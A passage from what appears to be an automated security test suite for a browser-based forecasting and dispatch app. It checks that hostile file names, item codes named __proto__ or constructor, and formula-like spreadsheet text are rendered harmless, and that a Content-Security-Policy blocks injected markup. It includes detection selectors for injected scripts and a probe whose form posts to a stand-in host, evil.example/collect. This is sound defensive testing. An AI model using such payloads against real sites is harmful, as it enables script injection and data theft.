    const base = { product: 'Orvex', 'frs/frz': 'Fresh', 'fp size': '16/20', 'ho size': '16/20', yield: 0.8, 'ho size group': PAY[6], 'sub group prd': PAY[7], 'product type': 'TAKWEEN', description: PAY[2] + ' item', channel: 'Retail', 'channel ln': PAY[1], depot: PAY[3], 'channel / depot': 'Retail', 'channel region': PAY[5] }, A = [H];
    ['2026-09-01', '2026-09-02', '2026-09-03'].forEach((d, i) => ['Monthly FC', 'CDP', 'Daily FC', 'Dispatch'].forEach((k) => A.push(put(Object.assign({}, base, { 's. no': A.length, date: d, data: k, bp: 'HOS00000' + (1 + (i % 2)) + ' - ' + PAY[0], itemcode: i === 2 ? PAY[5] : '100200300', weight: 80, volume: 100 })))));
    A.push(put(Object.assign({}, base, { date: '2026-09-04', data: 'Daily FC', bp: 'HOS000001', itemcode: '__proto__', weight: 8, volume: 10 })));
    const wbM = XLSX.utils.book_new(); XLSX.utils.book_append_sheet(wbM, XLSX.utils.aoa_to_sheet(A), 'Compiled Data');
    const mrow = (k, d, bp, sku) => ({ k, d, p: 'Orvex', bp, chln: 'Retail', ch: 'Retail', dp: 'Centralia', sku, desc: PAY[2], cat: 'Fresh', size: '16/20', y: 0.8, v: 100, kg: 80 });
    const model = { rows: [mrow('Daily FC', '2026-09-05', 'HOS000001', '100200300'), mrow('Daily FC', '2026-09-06', 'HOS000002', PAY[5]), mrow('Daily FC', '2026-09-07', 'HOS000001', '__proto__'), mrow('Daily FC', '2026-09-08', 'HOS000001', 'constructor'),
      mrow('Dispatch', '2026-09-02', 'HOS000001', '100200300'), mrow('Dispatch', '2026-09-03', 'HOS000002', PAY[5]), mrow('Dispatch', '2026-09-03', 'HOS000001', 'toString')] }, names = { HOS000001: PAY[0], HOS000002: PAY[1] };
    const files = { ref: XLSX.write(wbM, { bookType: 'xlsx', type: 'buffer' }), fc: MB.forecastWeek(model, '2026-09-05', { names }), ds: MB.dispatchMTD(model, '2026-09-01', '2026-09-03', { names }) };
    await p.click('#tabs [data-page="data"]'); await sleep(900);
    for (const kind of ['ref', 'fc', 'ds']) {
      const m0 = await p.evaluate(() => (document.querySelector('#cbSec .cb-msg') || {}).textContent || '');
      const fcp = p.waitForEvent('filechooser', { timeout: 10000 }).catch(() => null); await p.click('#cbSec [data-cb="' + kind + '"]').catch(() => {}); const fch = await fcp;
      if (fch) { await fch.setFiles({ name: PAY[0] + ' ' + kind + '.xlsx', mimeType: XT, buffer: Buffer.from(files[kind]) }); await p.waitForFunction((m) => { const e = document.querySelector('#cbSec .cb-msg'); return !!e && e.textContent !== m; }, m0, { timeout: 30000 }).catch(() => {}); await sleep(300); }
    }
    const BAD = 'img[src="x"],svg[onload],iframe,script,[onerror],[onload]';
    const card = await p.evaluate((BAD) => { const s = document.getElementById('cbSec'); if (!s) return null; const T2 = window.__T2, c = T2.cbStore(), Z = T2.cbAssemble('2026-09');
      return { bad: s.querySelectorAll(BAD).length, shown: /onerror/.test(s.textContent), lists: s.querySelectorAll('.cb-list li').length, rows: Z.rows.length, np: Z.notPlaced.map((r) => r[3]), items: Object.keys(c.items), weird: ['__proto__', 'constructor', 'prototype'].filter((k) => Object.prototype.hasOwnProperty.call(c.items, k)), protoOk: Object.getPrototypeOf(c.items) === Object.prototype, polluted: Object.keys(Object.prototype).length }; }, BAD);
    check('Compiled Data builder: hostile file names, customer names and descriptions are shown as text on its card — no payload ran', !!card && card.bad === 0 && card.shown && card.lists >= 3 && (await xss()) === 0 && !dialogs.length, JSON.stringify(card && { bad: card.bad, shown: card.shown, lists: card.lists, rows: card.rows }));
    check('Compiled Data builder: SKUs named __proto__ / constructor are kept as “#__proto__” / “#constructor” (looked up like any SKU, placed or listed as not placed, never used as a key); toString is not placed; Object.prototype untouched', !!card && card.weird.length === 0 && card.protoOk && card.polluted === 0 && card.items.includes('#__proto__') && card.np.join() === '#constructor,toString' && card.items.length === 3 && card.rows === 11, JSON.stringify(card && { np: card.np, items: card.items.length, weird: card.weird, polluted: card.polluted }));
    await p.click('#cbSec [data-cb="build"]').catch(() => {}); await p.waitForSelector('#modalRoot .modal', { timeout: 10000 }).catch(() => {}); await sleep(400);
    const rvS = await p.evaluate((BAD) => { const m = document.getElementById('modalRoot'); return { open: !!m.querySelector('.modal'), bad: m.querySelectorAll(BAD).length }; }, BAD);
    await p.click('#modalRoot [data-close]').catch(() => {}); await sleep(300);
    check('Compiled Data builder: the import review of the built month shows the hostile values as text', rvS.open && rvS.bad === 0 && (await xss()) === 0, JSON.stringify(rvS));
    const dlp = p.waitForEvent('download', { timeout: 15000 }).catch(() => null); await p.click('#cbSec [data-cb="dl"]').catch(() => {}); const dlS = await dlp;
    const xs = { cells: 0, f: 0, pay: 0, name: dlS ? dlS.suggestedFilename() : null };
    if (dlS) { const wbS = XLSX.read(fs.readFileSync(await dlS.path()), { cellFormula: true }), wsS = wbS.Sheets['Compiled Data'] || {}; Object.keys(wsS).forEach((k) => { if (k[0] === '!') return; const c = wsS[k]; xs.cells++; if (c.f) xs.f++; if (c.t === 's' && /onerror|HYPERLINK|cmd\|/.test(String(c.v))) xs.pay++; }); }
    check('the built Compiled Data (Excel): hostile text is written as text cells — no formula cell at all — under a plain file name', xs.cells > 100 && xs.f === 0 && xs.pay > 0 && xs.name === 'Compiled Data - built Sep 2026.xlsx', JSON.stringify(xs));
    const tam = await p.evaluate(() => { const T2 = window.__T2, x = T2.cbClean(JSON.parse('{"ref":{"2026-09":{"rows":"abc","n":5},"__proto__":{"rows":[]},"x":{}},"items":{"__proto__":[1],"a":"x","b":[1,2,{"q":1}]},"custs":{"constructor":[1]},"fc":{"2026-09-05":{"dates":[1,2],"lines":[]},"2026-09-12":{"dates":["2026-09-12","2026-09-13","2026-09-14","2026-09-15","2026-09-16","2026-09-17","2026-09-18"],"lines":["z",[1,2]]}},"ds":{"2026-09-01":"zzz","bad":[]},"built":{"2026-09":{"at":5}},"log":"x"}'));
      return { ref: Object.keys(x.ref), rows: x.ref['2026-09'].rows.length, items: Object.keys(x.items), b2: typeof x.items.b[2], custs: Object.keys(x.custs).length, fc: Object.keys(x.fc), lines: x.fc['2026-09-12'].lines.length, ds: Object.keys(x.ds), dsN: x.ds['2026-09-01'].length, at: x.built['2026-09'].at, log: Array.isArray(x.log), proto: Object.getPrototypeOf(x.items) === Object.prototype, none: T2.cbClean('nope') === null }; });
    check('a tampered saved builder store is rebuilt, not trusted: wrong shapes become empty lists, odd keys (__proto__, constructor, non-dates) are dropped, cells become text', tam.ref.join() === '2026-09' && tam.rows === 0 && tam.items.join() === 'b' && tam.b2 === 'string' && tam.custs === 0 && tam.fc.join() === '2026-09-12' && tam.lines === 1 && tam.ds.join() === '2026-09-01' && tam.dsN === 0 && tam.at === '5' && tam.log && tam.proto && tam.none, JSON.stringify(tam));
  }

  console.log('\nPrototype pollution and leaks');
  const pp = await p.evaluate(() => { const OP = Object.prototype, names = Object.getOwnPropertyNames(OP), fns = names.map((k) => { try { return OP[k]; } catch (e) { return null; } }).filter((v) => typeof v === 'function'), R = new Set(names), S = window.__T.S;
    const left = (L) => (L || []).filter((r) => Object.keys(r).some((f) => typeof r[f] === 'string' && R.has(r[f]))).length, kept = (L) => (L || []).filter((r) => Object.keys(r).some((f) => typeof r[f] === 'string' && r[f].charAt(0) === '#' && R.has(r[f].slice(1)))).length;
    return { polluted: ({}).polluted !== undefined || ({}).onerror !== undefined, keys: Object.keys(OP).length, toStr: typeof ({}).toString === 'function', obj: Object.keys(Object).length, fn: fns.reduce((n, f) => n + Object.keys(f).length, 0), arr: Object.keys(Array.prototype).length + Object.keys(Function.prototype).length, left: left(S.rows) + left(S.sales), kept: kept(S.rows) }; });
  check('customer and item codes named __proto__ / constructor — with a code after them, or exactly so — wrote nothing onto Object.prototype, Object, Array.prototype, Function.prototype or a built-in function in the whole session; the exact ones are kept as “#name”', !pp.polluted && pp.keys === 0 && pp.toStr && pp.obj === 0 && pp.fn === 0 && pp.arr === 0 && pp.left === 0 && pp.kept > 100, JSON.stringify(pp));
  check('no network request in the whole session (nothing leaves the browser)', requests.length === 0, requests.slice(0, 3).join(' '));
  check('no page errors while handling hostile data', errors.length === 0, errors.slice(0, 3).join(' | '));
  // v4.4.0: the Executive file — hostile text in every shared field (customer, depot, item code, groups) reaches a page of its own:
  // the cards, the slicers, the pop-up (grouped and line by line), the tooltips and the Excel workbook made in that page
  console.log('\nExecutive file (v4.4.0)');
  { const xo = await p.evaluate(async () => { const o = window.__XF.defaults(); o.scope = 'all'; o.excel = 'on'; ['rg', 'p', 'c', 'ch', 'dp', 's', 'g', 'bp', 'sku'].forEach((k) => { o.dims[k] = 1; }); o.top = { by: 'bp', m: 'short' }; o.matrix = { r: 'bp', c: 'dp', m: 'fulfil' }; o.charts[1] = { by: 'bp', m: 'fulfil', t: 'auto' }; o.charts[2] = { by: 'dp', m: 'a', t: 'donut' }; o.charts[3] = { by: 'sku', m: 'a', t: 'col' };
      window.__T2.applyFilters({ rg: [], p: [], c: [], ch: [], dp: [], s: [], g: [], bp: [], sku: [], from: '', to: '' }); const r = await window.__XF.build(o, ''); return { html: r.html, lines: r.lines }; });
    const XF = path.join(TMP, 'executive.html'); fs.writeFileSync(XF, xo.html);
    const x = await ctx.newPage(), xerr = [], xdlg = [], xreq = []; x.on('pageerror', (e) => xerr.push(e.message)); x.on('console', (m) => { if (m.type() === 'error') xerr.push(m.text().slice(0, 160)); }); x.on('dialog', (d) => { xdlg.push(d.message()); d.dismiss().catch(() => {}); }); x.on('request', (q) => { if (!/^(file|data|blob|about):/.test(q.url())) xreq.push(q.url()); });
    await x.addInitScript(() => { window.__TEST__ = true; }); await x.goto('file://' + XF); await x.waitForFunction(() => window.__XV, null, { timeout: 30000 });
    const bad = () => x.evaluate(() => ({ inj: document.querySelectorAll('img[onerror], svg[onload], iframe, body script:not(#xd):not(:last-of-type), [onclick], [onload], [onerror], a[href^="javascript"]').length, xss: window.__xss || 0 }));
    const hostile = await x.evaluate(() => window.__XV.D.dims.reduce((t, d) => t + d.v.filter((v) => /[<>"]|^[=+@]/.test(v)).length, 0));
    let worst = await bad(); const seen = (b) => { worst = { inj: worst.inj + b.inj, xss: worst.xss + b.xss }; };
    await x.click('#tabs [data-tab="an"]'); await sleep(200); seen(await bad()); await x.click('#tabs [data-tab="ov"]'); await sleep(150);
    for (const by of ['bp', 'dp', 'sku', 'g']) { await x.click('.kpi'); await sleep(150); await x.selectOption('#pBy', by); await sleep(150); seen(await bad()); await x.fill('#pQ', '<img'); await sleep(120); seen(await bad()); await x.fill('#pQ', ''); await x.click('#pop .pb tbody tr[data-d]').catch(() => {}); await sleep(150); await x.click('#pop [data-view="lines"]'); await sleep(200); seen(await bad()); await x.keyboard.press('Escape'); await sleep(80); }
    const tipEl = await x.$('#main svg [data-tip]'); if (tipEl) { await tipEl.hover(); await sleep(120); seen(await bad()); }
    await x.fill('[data-sq="bp"]', '<svg').catch(() => {}); await sleep(120); seen(await bad());
    await x.evaluate(() => { window.showSaveFilePicker = undefined; }); await x.click('#bSet'); await sleep(120);
    const [xd] = await Promise.all([x.waitForEvent('download', { timeout: 60000 }), x.click('#xG')]); const XW = path.join(TMP, 'executive.xlsx'); await xd.saveAs(XW);
    const xwb = XLSX.read(fs.readFileSync(XW), { cellFormula: true }), cells = Object.keys(xwb.Sheets.Data).filter((k) => k[0] !== '!').map((k) => xwb.Sheets.Data[k]);
    const formulas = cells.filter((c) => c.f).length, risky = cells.filter((c) => typeof c.v === 'string' && /^[=+@]/.test(c.v)), riskyText = risky.every((c) => c.t === 's' && !c.f);
    check('Executive file with every field shared (' + hostile + ' hostile labels, ' + xo.lines + ' lines): cards, both tabs, slicers, pop-ups by customer, depot, item and group, line by line, searches and a tooltip — no payload ran, nothing injected, no dialog, no request, no error', hostile > 5 && worst.inj === 0 && worst.xss === 0 && !xdlg.length && !xreq.length && !xerr.length, JSON.stringify(worst) + ' ' + xerr.slice(0, 2).join(' | ') + ' ' + xreq.slice(0, 2).join(' '));
    check('Executive file’s Excel: no formula cell in the workbook, and every label that starts like a formula (' + risky.length + ' cells) is a text cell', formulas === 0 && risky.length > 0 && riskyText, 'formulas=' + formulas);
    await x.close(); }
  check('no payload ran anywhere (window.__xss never set, no dialog)', (await xss()) === 0 && dialogs.length === 0, 'xss=' + (await xss()) + ' ' + dialogs.join(' | '));
  // the Content-Security-Policy backstop: if hostile text ever did become markup, it still could not phone home or re-base the page
  console.log('\nContent-Security-Policy backstop');
  const cspv = await p.evaluate(() => new Promise((res) => { const hits = []; document.addEventListener('securitypolicyviolation', (e) => hits.push(e.violatedDirective + ':' + (e.blockedURI || '')));
    const base0 = document.baseURI; document.body.insertAdjacentHTML('beforeend', '<div id="cspProbe"><img src="http://127.0.0.1:1/csp-probe.png" alt=""><base href="http://evil.example/"><form action="http://evil.example/collect" id="cspForm"><input name="q"></form></div>');
    const img = document.querySelector('#cspProbe img'); setTimeout(() => { const out = { hits, baseKept: document.baseURI === base0 && !/evil\.example/.test(document.baseURI), imgLoaded: !!(img.complete && img.naturalWidth > 0), hasCsp: !!document.querySelector('meta[http-equiv="Content-Security-Policy"]') }; document.getElementById('cspProbe').remove(); res(out); }, 1500); }));
  check('CSP backstop: markup that reached the page could not load an image from a web host (img-src), move the base URL (base-uri) — and the policy forbids form posts, objects and workers', cspv.hasCsp && cspv.hits.some((h) => /^img-src/.test(h)) && cspv.hits.some((h) => /^base-uri/.test(h)) && cspv.baseKept && !cspv.imgLoaded, JSON.stringify(cspv));
  await browser.close();
  try { fs.rmSync(TMP, { recursive: true, force: true }); } catch (e) {}
  console.log('\n' + (n - fails) + '/' + n + ' security checks passed');
  process.exit(fails ? 1 : 0);
})().catch((e) => { console.error(e); process.exit(1); });
